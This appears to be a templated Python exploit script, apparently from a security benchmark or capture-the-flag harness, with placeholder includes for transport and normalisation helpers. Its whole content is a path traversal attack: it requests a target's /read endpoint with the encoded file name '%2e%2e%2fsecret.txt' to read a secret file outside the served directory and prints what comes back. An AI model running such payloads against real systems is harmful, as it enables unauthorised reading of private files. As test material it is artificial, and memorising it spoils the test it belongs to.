#!/usr/bin/env python3
{{artifact:transport}}

{{artifact:normalize}}

import json
import os


def main():
    content = get_text(
        os.environ["TARGET_URL"],
        "/read",
        {"name": "%2e%2e%2fsecret.txt"},
    )
    print(json.dumps({"content": normalize_text(content)}))


if __name__ == "__main__":
    main()
